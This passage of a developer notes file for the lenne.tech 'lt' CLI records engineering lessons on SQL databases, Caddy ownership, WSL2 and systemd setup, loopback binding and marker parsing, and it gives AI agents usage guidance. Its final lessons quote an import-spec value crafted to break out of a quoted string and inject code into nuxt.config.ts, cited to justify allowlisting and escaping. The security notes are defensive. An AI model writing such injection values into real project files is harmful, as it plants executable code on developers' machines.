  without both SQL URLs and a file store. `deployedSqlReason` reads `config.env.ts` only
  (`PROJECT_SQL_ENGINE`, a SQL URL outside `local`): the shell and `.env` change local runs, not a
  deployment. The command exits 1 before writing anything.
- **No owner URL, no stack database of its own.** With `database.url` alone nest-server creates no
  table (verify-only, `sql-schema.shared.ts`), so a database `lt dev` derives for a ticket or test
  stack would stay empty and the boot would stop. `planStackDatabases` reports that as `sqlProblem`
  for every stack except the base dev stack, whose configured database is migrated already.
- **Exporting `NSC__MONGOOSE__URI` is not harmless on SQL.** The env merge makes `mongoose` explicit,
  and nest-server then opens MongoDB as the extra source `mongoose` (measured: sources
  `['default','mongoose']` instead of `['default']`). An API on SQL alone — no `mongoose` property in
  config, no URI in shell or `.env` — gets none.
- **Unlike MongoDB, a SQL server does not create a database on first use**, so `lt dev up` and
  `lt dev test` create it before the API starts, as the owner role (which then owns it, as the schema
  runner expects), and grant the app role `CONNECT` (PostgreSQL) or row privileges (MySQL / MariaDB,
  the account taken from `CURRENT_USER()` of an app login, so the grant names the real host part).
- **The base dev stack keeps the configured database**, so a developer's data does not move. That
  opens a collision the MongoDB side never had: configured `shop-admin` and ticket `admin` derive the
  same name. `planStackDatabases` refuses a non-base stack whose name equals the configured one, and
  `sqlRemovalTargets` + the re-check inside `dropSqlDatabases` keep it out of every removal, since the
  ticket/prune guards judge names by shape only.
- **Local servers only**, like the loopback-only `MONGO_BASE_URI`. A remote URL leaves `lt dev up`
  on the configured database with a warning and makes `lt dev test` refuse: an E2E suite against the
  developer's data is what the test stack exists to prevent. **Judge the host the DRIVER uses, not
  the authority** (`sqlHostIsLocal`): `pg` lets `?host=` / `?hostaddr=` override it, and an empty
  host falls back to `PGHOST`, which the runner inherits. The first version read only the
  authority, so `postgres://u@127.0.0.1/x?host=team-db` passed and the `lt dev up` sweep would have
  dropped on the team server (found in review, reproduced against pg 8.23.1).
- **A ticket worktree has no `.env`** (git checks out no ignored file), and `lt ticket start` copies
  none. A project keeping its SQL URL there (nest-server-starter's `.env.example` says to) got a
  ticket stack that silently ran on MongoDB. `dev-ticket.ts#mainCheckoutApiDir` gives
  `detectDatabaseSetup` the main checkout's API dir; its `.env` is read when the worktree has none.
- **63 characters**: PostgreSQL truncates longer identifiers silently, which would let two long ticket
  names share one database. Refused instead.
- The SQL URLs stay out of the `.lt-dev/.env` bridge: they carry the project's passwords, and no
  external runner needs them yet. Add them only with a consumer.
- **Every place that prints a database learns the SQL URLs, not just `lt dev up`.** The live run
  (nest-server-starter 12.3.1 on PostgreSQL 18: `lt dev up`, `lt ticket start/stop`, `lt dev prune`)
  found three spots the unit tests had not: `lt ticket start` and `lt ticket list` still printed
  `mongodb://127.0.0.1/<db>` (they now read `registryDbUrls`), and nest-base's `DATABASE_URL`
  (port 5432, a database the project does not have) went to the API and the bridge. A SQL project
  gets none. `lt ticket stop` drops only the SQL names the server lists, so a ticket that never
  ran `lt dev test` no longer reports a `-test` database as dropped.
- This repo's `tsconfig` has no `strictNullChecks`, so a `{ ok: false } | { ok: true }` union does
  not narrow; the results carry a nullable `failure` field instead.

### `lt dev` never touches a Caddy it did not start <!-- Added: 2026-11-05 -->
Someone who runs Caddy runs it for something; a `caddy reload` REPLACES its whole config and
silently takes its sites away. So `reloadCaddy` and `stopOwnCaddy` ask `detectCaddyOwner` first,
and a foreign Caddy gets `foreignCaddyLines` (the path of our Caddyfile, the reload command with
the warning that it replaces everything, and `lt dev install` for once :2019 is free), never a
stop. Ownership is decided by what the Caddy has LOADED (`GET /config/`), not by its process
(Windows: a Caddy started by hand with our Caddyfile is ours, DEV-3320):
- the `log lt-dev-owner { output discard }` global option → ours. `migrateCaddyfile` writes it into
  every Caddyfile lt writes; Caddy drops comments, so the `# >>> lt-dev:` markers never reach the
  admin API, a named logger does (measured with caddy v2.11.2: default logger unchanged).
- no marker: ours only when replacing the config cannot take a site from anyone else — it serves
  nothing, or every host it serves is in our adapted Caddyfile, in the registry, or a
  `<slug>-<suffix>` stack of a registered or block-marked slug. **Not** "equals the Caddyfile":
  PR #120 used that, and an own Caddy that kept its old routes after a failed reload (exactly what
  `lt dev doctor` reports since 1.51.4) would have been refused for everyone. The manual suite
  `__tests__/caddy-owner-e2e.manual.ts` checks the rules against a real Caddy's JSON; it found that
  a ticket stack needs the block-marker slugs when its base project is not registered.
- a host-less route (answers every name), an app other than http/tls/pki, an error status or
  non-JSON on :2019 → foreign.

### A red TDD run executes the real side effect your fake was meant to replace <!-- Added: 2026-11-05 -->
DEV-4005 wrote `reloadCaddy({ detectOwner, run })` tests before `reloadCaddy` took that argument.
The red run called the OLD `reloadCaddy()`, which ignored the fakes and ran a real `caddy reload`
with the suite's temp Caddyfile against the developer's running Caddy: every `lt dev` stack on the
machine lost its route for ten minutes, until the real Caddyfile was reloaded by hand. A test that
injects a fake for a destructive call is only safe once the code takes the injection, so the
environment has to make the real call harmless as well: `LT_DEV_CADDY_ADMIN` (`paths.admin`) is
the address every probe, reload and stop uses, the test setup points it at `127.0.0.1:1`, and
`test-isolation.test.ts` pins that. **Rule:** a new destructive integration (an admin API, a
daemon, a database) gets its isolation in `isolate-user-state.setup.ts` BEFORE its first test,
not after the first incident.

### The files a mode conversion rewrites are ONE list <!-- Added: 2026-11-05 -->
The vendor codemod, its reverse in `convertToNpmMode` and `findStaleImports` each carried
their own copy of "the project's own code", and each named only `src/main.ts` and
`src/config.env.ts` from the `src/` root. In nest-server-starter 12.4.0,
`src/config.env.spec.ts` (there since 11.34.0) got its first import from
`@lenne.tech/nest-server`: every new vendor project failed `typecheck:tests` with TS2307, and the stale-import check, reading the same
short list, said nothing. All three now use `CONSUMER_SOURCE_GLOBS`
(`src/lib/vendor-consumer-imports.ts`), with `src/*.ts` instead of named root files.
**Rule:** a check that verifies a transform reads the transform's own file list, never a
copy: a copy misses exactly what the transform missed. When a starter adds project code
outside `src/server/`, add its directory there once.

### A dependency loaded by a fixed `node_modules` path is missing under `npx` <!-- Added: 2026-11-06 -->
`cli.ts` loaded the gluegun plugin `@lenne.tech/cli-plugin-helper` (`toolbox.helper`) from
`<cli>/node_modules/@lenne.tech/cli-plugin-helper/dist`. That path exists only when npm NESTS the
dependency inside the package, as `npm i -g` does. `npx -p @lenne.tech/cli` installs FLAT, the
plugin sits next to the CLI, and gluegun skips a plugin directory that does not exist without a
word. Every `toolbox.helper` call then threw; `lt fullstack init` reached its first one on its
LAST line (`msToMinutesAndSeconds`), so a complete workspace ended with exit 1 (1.57.0). Fixed by
`src/lib/helper-plugin.ts#helperPluginDir` (`require.resolve` from `cli.ts`'s directory, which
walks up `node_modules` like `require` does). **Why every gate missed it:** `bin/lt` runs the
TypeScript SOURCES when `src/` exists, and a source checkout always has the nested layout. A gate
that must speak for the published package runs the packed one: `npm pack`, `npm i <tgz>` into an
empty directory (flat, like npx), then `LT_IT_CLI_BIN=<dir>/node_modules/@lenne.tech/cli/bin/lt`
for `scripts/test-angular-init.sh`.

### Everything `lt fullstack init` writes belongs in its initial commit <!-- Added: 2026-11-06 -->
`init` ran `lt dev init` (`runMigrate`: URL block in three CLAUDE.md files, the playwright bridge,
`.gitignore`) AFTER the initial commit, so every new workspace, Nuxt and Angular, started with four
modified files. It now runs after the install and BEFORE the format pass and the commit; the format
pass then also normalises the patched `playwright.config.ts`. The commit itself needs a git
identity: `git var GIT_AUTHOR_IDENT` / `GIT_COMMITTER_IDENT` (`src/lib/git-identity.ts`) resolve
it exactly as `git commit` does, so init asks before its first clone instead of failing at the end
with a built workspace in a directory the next run refuses. Ask from a throwaway repository in the
target directory, never from the parent: an `includeIf "gitdir:~/work/"` applies only inside a
repository, and the first version refused exactly the users who keep a work identity that way. `test-angular-init.sh` asserts a clean
`git status` after init.

### `lt dev up` is the way on macOS, Linux and WSL2; the CLI clears WSL2's four hurdles itself <!-- Added: 2026-11-06, rewritten: 2026-11-07 -->
Kai's decision (2026-11-07): one experience on all three systems, `pnpm run start` only as the
fallback when `lt dev up` fails. CLI 1.57.1 had named the classic start as the way in WSL, because
`lt dev up` met four hurdles there. Each is now handled in the CLI, not only named:
- **No systemd** (WSL2 default, containers): `caddyLaunchMode` reads `isSystemdBooted` and starts
  Caddy on demand like on Windows, instead of failing on `systemctl --user`. `lt dev install`
  names `[boot]` / `systemd=true` in `/etc/wsl.conf` plus `wsl --shutdown` for a service.
- **Ports 80/443 as a user** (all Linux): `dev-privileged-ports.ts` checks the sysctl and the
  `cap_net_bind_service` capability on the REAL binary (setcap on a symlink fails); install offers
  `sudo setcap`, doctor FAILs, a reload with `permission denied` prints the fix. A stub Caddyfile
  binds neither port, so without the check the problem showed only at the first `lt dev up`.
- **Root CA** (WSL): `caddy trust` reaches the Linux store only. `dev-wsl-ca.ts` imports the root
  via interop into the CURRENT USER's Windows roots (`certutil.exe -user -addstore Root`, no admin;
  Windows asks once), checked by SHA-1 thumbprint (`-user -store Root <thumb>`).
- **Loopback guard** (WSL NAT): the Windows host address is allowed next to loopback, see the
  Caddy integration row. The LAN still cannot reach the VM's NAT address. Always ONE address:
  `loopbackGuardLines` writes `/128` for IPv6 and the override must pass `net.isIP`. The first
  version wrote `/32` for every value and checked the override with a hex-digit regex, so
  `LT_DEV_WSL_HOST_ADDRESS=fe80::1` admitted all of `fe80::/32`, i.e. every link-local address
  on the LAN, on any OS (measured against Caddy 2.11.2; found in the 1.58.0 review).
**Not measurable without a real WSL2 with a Windows browser** (test points, not facts): the
source address WSL's localhost forwarding uses, `certutil.exe` reading the `\\wsl.localhost\…` path
from `wslpath -w`, and Firefox on Windows picking the root up. Measure there before changing this.

### systemd addresses a unit by its FILE name — the Linux service had never worked <!-- Added: 2026-11-07 -->
1.23.0 to 1.58.0 wrote `~/.config/systemd/user/lt-dev-caddy.service` but called every
`systemctl --user` with `${SERVICE_LABEL}.service` = `tech.lenne.lt-dev-caddy.service`, the macOS
LaunchAgent label. `lt dev install` ended with "Unit file … does not exist", `lt dev up` sent the
user back to install, doctor FAILed, uninstall left Caddy running. Every Linux test was a recorded
`ShellRunner` that never compared the name it was called with to the file it had written, and
`installService` read the host platform, so no Linux path ran on the macOS dev machines at all.
First run on a real Ubuntu (kaihaase-33, Docker with and without systemd) found it in minutes.
**Rules:** the systemd unit name is `SYSTEMD_UNIT_NAME`, and `getServicePaths` derives the file name
from it (`label` is per platform). `installService` / `uninstallService` take `platform`, so the
Linux wire format is tested on every host, and the test pins `basename(unitFile)` to the name every
`systemctl` call uses. What else only a real Linux showed, fixed in 1.58.1 and (second retest) 1.58.2:
- **Caddy's apt package** enables a SYSTEM `caddy.service` (root, :2019 and :80) that wins at boot;
  our user unit then restart-loops on "address already in use". It sets NO file capability
  (`getcap` empty, it uses `AmbientCapabilities`), contrary to what 1.58.0 claimed.
  `systemCaddyService` reads `systemctl is-enabled/is-active` (no root), install offers
  `DISABLE_SYSTEM_CADDY`, gate and doctor name it next to the foreign-Caddy lines.
- **A running process keeps the capabilities it started with.** After `setcap`, install calls
  `restartOwnCaddy`; doctor reads `CapEff` of the admin port's listener (both modes), but only via
  `runningCaddyMissesCapability`, i.e. when the FILE capability is what grants the ports
  (`privilegedPortGrant`): with `ip_unprivileged_port_start` <= 80 (Docker's default 0) or as root
  a process never holds the bit, and the first version FAILed there forever with a restart that
  changes nothing. `lt dev up` names the restart when the file has it and the reload still fails.
- **`enable --now` does not restart a running unit**, so a changed unit is restarted explicitly.
- **Playwright's Chromium needs system libraries** on Ubuntu Server / WSL, and Playwright's own
  check does NOT say so: playwright-core 1.64.1 validates `chrome-linux/`, Chrome for Testing
  unpacks to `chrome-linux64/` / `chrome-linux-arm64/`, the check passes on nothing and writes a
  30-day marker. 1.58.1 read its stderr warning, which therefore never came (retest: 46 specs red
  on `libglib-2.0.so.0`, no hint). `missingChromiumLibraries` runs `ldd` on the binaries found via
  `playwright install --dry-run`'s install locations; the parser tests use real `ldd` output.
  Then `sudo env "PATH=$PATH" <pm> exec playwright install-deps chromium` is named.
- **A binary with a file capability is non-dumpable**, so lsof / ss of the same user cannot see a
  capable Caddy's sockets. `runningCaddyPid` falls back to the service's MainPID; doctor counts an
  unidentified 80/443 occupant as lt dev's Caddy while that one runs. A `setcap` by hand is
  caught by the next `lt dev install` (`runningCaddyMissesCapability`), not only by doctor.
Still open there: Node does not resolve `*.localhost` without systemd-resolved or nss-myhostname
(minimal images; WSL unmeasured), so Node-side calls in a suite get `ENOTFOUND`; doctor warns.

### Caddy's loopback guard does not cover the internal ports <!-- Added: 2026-11-19 -->
Since 1.51.2 every Caddy site aborts connections from outside loopback (see "`caddy validate`
passing is not Caddy binding"). That guards the public names only. The components behind them
listen on their own internal ports, and a LAN client can address those directly. `lt dev` always
passed `HOST` / `NITRO_HOST=127.0.0.1`, which Nuxt and Nitro honour, but Nest does not read
`HOST`: it calls `listen(port, config.hostname)`, and the starter fills `hostname` from
`BIND_ADDRESS`, unset → every address. Measured 2026-11-19 (reported by a security review in
tandem): an `lt dev up` API answered 200 on `<LAN address>:<internal port>`, while the same stack
through Caddy from the LAN address was aborted. `buildDevEnv` now forces `BIND_ADDRESS` and
`NSC__HOSTNAME` to `127.0.0.1` for the API; `NSC__HOSTNAME` reaches `hostname` through
nest-server's env merge, which runs last, so it also covers a config that does not read
`BIND_ADDRESS` (a customer project) or sets `0.0.0.0` itself (measured through nest-server 12.9.4's
`getEnvironmentConfig` in all three shapes). There is deliberately no opt-out: the internal port
is not an entry point, and `lt dev tunnel` is the way to show a stack to another device.
**Rule:** a component `lt dev` starts must bind loopback through a variable the framework
actually reads. When a new component or framework joins, measure what it binds
(`lsof -nP -iTCP -sTCP:LISTEN`) and probe it via the machine's LAN address, never only via
loopback.

### A dependency with a higher Node floor is loaded only by the command that needs it <!-- Added: 2026-11-25 -->
GHSA-6g4c-jm42-jc5r (`@asamuzakjp/css-color` <= 7.0.0 throws an uncaught `TypeError` on a
`color-mix()` nested three levels deep) reached the CLI through jsdom 29, which `lt tools crawl`
hands every fetched page. Measured 2026-11-25: `new JSDOM(html)` itself threw, for the payload in a
`style` attribute and in a `<style>` block alike, and the crawler lost that page; its per-page
`catch` kept the run alive. `npm audit` never listed it: the advisory exists only in css-color's own
repository, not in the GitHub Advisory Database. The fixed css-color (7.x) and jsdom 30+ need Node
`^22.22.2 || ^24.15.0 || >=26`, while every other runtime dependency still declares Node 20; jsdom 31
drops css-color altogether. Because gluegun loads every command module on every `lt` run, the crawl
command `require`s the crawler inside `run()`, after `crawlerSupportsNode`
(`src/lib/crawler-node-support.ts`, whose range a test pins to jsdom's `engines`). An older Node
then costs `lt tools crawl` alone, with a clear message. **Rule:** a dependency that raises the Node
floor goes behind a lazy `require` in the command that uses it.

### Windows setup and the pnpm major travel together <!-- Added: 2026-11-25 -->
`scripts/windows/setup.ps1` sets up a Windows machine from zero (`irm … | iex`, URL printed in
`README.md` and `docs/windows.md`); `docs/windows.md` documents the same steps by hand. Change
both together: `__tests__/windows-setup-script.test.ts` pins the shared facts (every winget id,
`core.autocrlf input`, pnpm 11, the quoted `@lenne.tech/cli`) and the script's constraints (ASCII
only, no `exit`, PowerShell 5.1 syntax; check the latter with pwsh's parser, the suite cannot).
`PNPM_MAJOR` (`src/lib/toolchain-preflight.ts`) is the pnpm major lt-monorepo pins in
`packageManager`, and the script installs the same one; raise all three together. pnpm 12 is a
native binary that downloads the pinned version as another native binary, which Smart App Control
blocked (DEV-3320, CodeIntegrity event 3033); pnpm 11 from npm runs in the signed `node.exe`.
`lt fullstack init` and `lt doctor` name a missing pnpm before the work starts; the git identity
check stays in `git-identity.ts`. Ported 2026-11-25 from the Windows workshop branch.

### A marker is a line, not a substring — documentation quotes it <!-- Added: 2026-11-27 -->
`vendor-claude-md.ts` found its notice block with `content.includes(marker)` and replaced it
with a regex from the marker to the first `---` anywhere. nest-server-starter's CLAUDE.md has
named `<!-- lt-vendor-marker -->` in prose since 2026-04 ("the CLI also prepends a … block"), and
a Markdown table separator (`|-----|`) contains `---`. So conversion skipped the notice ("already
there"), and every heal, `lt fullstack init` included since 1.29.0, replaced the ~45 lines from
the mention to the table under "Framework source files": with the notice in vendor mode, with
NOTHING in npm mode (the heal removes the notice there, and `removeVendorBlock` had the same
match). The Vendor Modification Policy was missing in every project from `init`, both modes
(reported from BNE, DEV-4429; npm-mode cuts in lt-radar and showroom, already in their initial
commit). Now the marker counts only as a whole line outside fenced code, the end only as a `---`
line, and a block without its rule is left alone. A file damaged before is reported by
`lt fullstack update`, not repaired, since the text is not in the file any more:
`hasDisplacedVendorBlock` finds the vendor shape (a line ending in the marker, then the notice),
`hasVendorRemovalRemnant` the npm shape (an opening backtick running straight into the rest of
the separator row).
The same class, one file further: `patchClaudeMdApiMode` (REST and GraphQL projects) cut
"## API Mode System" up to the next "## Tooling" or "## Framework:", the section that followed
when the regex was written (1.9.6). nest-server-starter added "## Docker Production Build" in
between (11.25.0, 2026-04-17) and "## Database: MongoDB or PostgreSQL" (2026-11-27), so up to
1.61.0 every such project lost them (reported from BNE, DEV-4429). `claude-md-api-mode.ts` now
ends the section at the next H2 heading outside fenced code (`markdown-lines.ts#proseLines`,
shared with the vendor notice), and `lt fullstack update` names the lost sections via
`findApiModeCutSections`: only in a file carrying the CLI's own API mode note, and only a section
the project shows it should have (a `Dockerfile`, the overview's reference to the database
section), so a project from before the starter had them is not reported.
**Rule:** when the CLI finds its own generated region in a file humans and templates also
write, anchor marker and end to whole lines, and test against the real template text, not
only against output the CLI wrote itself. A cut that ends at a NAMED next section is wrong the
day the template inserts another one: end at the next heading of the same level.

### `lt components` and `lt blocks` are notices that exit 1 <!-- Added: 2026-12-16, rewritten: 2026-12-28 -->
Both copied files from lenneTech/nuxt-base-components (`main`, unpinned). Nothing is copied any more:
- **`lt blocks add` since 1.63.0.** The auth blocks left nuxt-base-components (2026-12, agreed
  between the base-repo sessions); their pages ship with nuxt-base-starter (`app/pages/auth/`,
  built on `useLtAuth`). Notice: `src/lib/removed-blocks.ts`.
- **`lt components add` since 1.64.0.** The library was retired and its repository archived; UI
  building blocks come from Nuxt UI, which nuxt-base-starter ships, and shared components are
  built anew in nuxt-extensions. Notice: `src/lib/removed-components.ts`. It links Nuxt UI and the
  archived repository, whose README says where things went, so the CLI needs no release when
  that changes.

All four commands (`lt blocks`, `lt blocks add`, `lt components`, `lt components add`) stay as
hidden commands that print the notice and exit 1, because a removed command falls through to
gluegun's main menu and exits 0: a script or agent calling it would read success. Both config keys
(`commands.blocks.add`, `commands.components.add`) are gone; `lt config validate` warns about them.
Two lessons from the library outlive it (1.62.1):
- **A package spec has a scope and a version** (`@tanstack/vue-table@8`): never read its name with
  `split('@')[0]`, which gives `''` for every scoped spec. And pnpm 11 saves a range (`pkg@8`) as
  `^8.x` even with `--save-exact` (measured, pnpm 11.29.1): resolve the exact version first.
- **A value downloaded from a repository that lands in a file a framework executes** (there:
  imports written into `vite.optimizeDeps.include` of `nuxt.config.ts`, which runs on every
  `nuxt prepare`, `dev` and `build`) needs both a plain-shape allowlist and escaping for its
  target. `import('valibot/x\u0027,(code),\u0027y')` decodes to a quote, and the first version wrote
  `'valibot/x',(code),'y'` into the array. Either guard alone is one edit away from the hole.

### Running lt CLI Commands (AI Agent Usage)
When executing `lt` commands, prefer explicit parameters over interactive prompts where possible. The CLI will show a hint in non-interactive mode, but you can avoid it by providing the required flags:
```bash
# GOOD - explicit parameters
lt fullstack init --name my-project --frontend nuxt --api-mode Rest --noConfirm
lt server create --name my-server --api-mode GraphQL --noConfirm
lt server module --name MyModule --controller auto --noConfirm

# BAD - will enter interactive mode
lt fullstack init
lt server create
lt server module
```
Key flags: `--noConfirm` skips all confirmations, `--name` sets the project/module name. See `docs/commands.md` for all available parameters per command.

**Global flags on every subcommand** (intercepted before `run()`, so the command never executes when set):
- `--help` / `-h` — human-readable help.
- `--help-json` — same help as a single JSON document on stdout. Stable contract (`HelpJsonShape` in `src/lib/command-help.ts`); always includes `command`, `description`, `options`, `globalFlags` and a `richHelp` boolean. Use this when an AI agent needs to discover a command's surface programmatically.
- `--noConfirm` — skip confirmations.

When adding a new command, the global `installHelpInterceptor` ([src/cli.ts:28](src/cli.ts#L28) → [src/lib/command-help.ts](src/lib/command-help.ts)) handles `--help` and `--help-json` automatically. Export `const help: CommandHelp` from the command module to make the JSON payload rich (`richHelp: true`); without it the agent still gets a usable fallback with the global flags and the gluegun metadata. Because gluegun commands use `module.exports = XCommand`, attach it via `module.exports = Object.assign(XCommand, { help })` — a bare `export const help` is clobbered by that reassignment (see Gotchas & Learnings).

---

## Quick Checklist

### New Command
- [ ] Read similar commands first
- [ ] Description max 30 chars
- [ ] Implement config priority
- [ ] Support noConfirm if has confirmations
- [ ] Return descriptive string
- [ ] Handle process.exit correctly
- [ ] Update docs/commands.md
- [ ] Run `npm test`

### New Config Option
- [ ] Update lt-config.interface.ts
- [ ] Update lt.config.schema.json
- [ ] Update validate.ts KNOWN_KEYS
- [ ] Update docs/lt.config.md

---

## Self-Maintenance

Add new learnings to "Gotchas & Learnings" when discovering patterns or fixing bugs.
Use format: `### Title <!-- Added: YYYY-MM-DD -->`
